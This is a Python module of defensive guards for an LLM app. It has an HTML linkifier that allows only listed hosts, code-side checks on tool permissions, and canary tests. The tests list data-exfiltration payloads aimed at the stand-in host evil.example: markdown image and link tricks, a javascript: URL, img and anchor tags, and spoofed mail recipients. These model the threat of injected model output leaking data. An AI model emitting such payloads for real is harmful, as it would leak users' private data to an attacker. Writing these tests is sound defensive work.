"""Controls that stay outside the model, and canary tests that check them without opinion."""
import html
import re

# @@ guard
ALLOWED_HOSTS = {"docs.example.com"}
URL = re.compile(r"https://([a-z0-9.-]+)(/[\w.~/?#=&%+-]*)?", re.ASCII)
RECIPIENT = re.compile(r"[A-Za-z0-9._%+-]+@example\.com")


def to_html(text):
    """All model output is plain text. Only this code creates links, and only to known hosts.
    Put the result into the page as it is. A Markdown renderer after this would undo the protection."""
    parts, end = [], 0
    for m in URL.finditer(text):
        parts.append(html.escape(text[end:m.start()]))
        shown = html.escape(m[0])
        parts.append(f'<a href="{shown}">{shown}</a>' if m[1] in ALLOWED_HOSTS else shown)
        end = m.end()
    return "".join(parts) + html.escape(text[end:])


def allowed(tool, args, user, orders, saw_untrusted):
    """Decided in code, with the rights of the user. The model has no vote here."""
    if tool == "read_order":
        order = orders.get(args["order_id"])       # the owner comes from OUR data, never from the arguments
        return order is not None and order["owner"] == user
    if tool == "send_mail":                        # private data + untrusted text + way out = no
        return not saw_untrusted and RECIPIENT.fullmatch(args["to"]) is not None
    return False                                   # everything unknown is refused
# @@ end


if __name__ == "__main__":
    def targets(text):
        """Everything that a browser would open or load by itself or after a click."""
        return re.findall(r'(?:href|src)\s*=\s*"([^"]*)"', to_html(text)) if "<" in to_html(text) else []

    leak = "d=CANARY-7421"
    attacks = [
        f"![x](https://evil.example/log?{leak})", f"[ok](https://evil.example/?{leak})",
        f"[a [b]](https://evil.example/?{leak})", f"[ok][1]\n\n[1]: https://evil.example/?{leak}",
        f"https://docs.example.com.evil.example/?{leak}", f"[ok](javascript:send('{leak}'))",
        f'<img src="https://evil.example/?{leak}">', f"<a href='//evil.example/?{leak}'>x</a>",
    ]
    for attack in attacks:
        assert targets(attack) == [], attack
        assert "<" not in to_html(attack), attack                       # no tag at all survives
    assert targets(f"https://docs.example.com@evil.example/?{leak}") == ["https://docs.example.com"]
    assert targets("See https://docs.example.com/a?b=1&c=2.") == ["https://docs.example.com/a?b=1&amp;c=2."]

    orders = {"17": {"owner": "asha"}, "18": {"owner": "ravi"}}

    def may(tool, args, untrusted=False):
        return allowed(tool, args, "asha", orders, untrusted)

    assert may("read_order", {"order_id": "17"}, untrusted=True)
    assert not may("read_order", {"order_id": "18", "owner": "asha"})   # a claimed owner changes nothing
    assert not may("read_order", {"order_id": "99"})
    assert may("send_mail", {"to": "team@example.com"})
    assert not may("send_mail", {"to": "team@example.com"}, untrusted=True)
    for bad in ("x@evil.example,team@example.com", "x@evil.example team@example.com", "team@example.com\n", "@example.com", "a@b@example.com"):
        assert not may("send_mail", {"to": bad}), bad
    assert not may("run_shell", {})
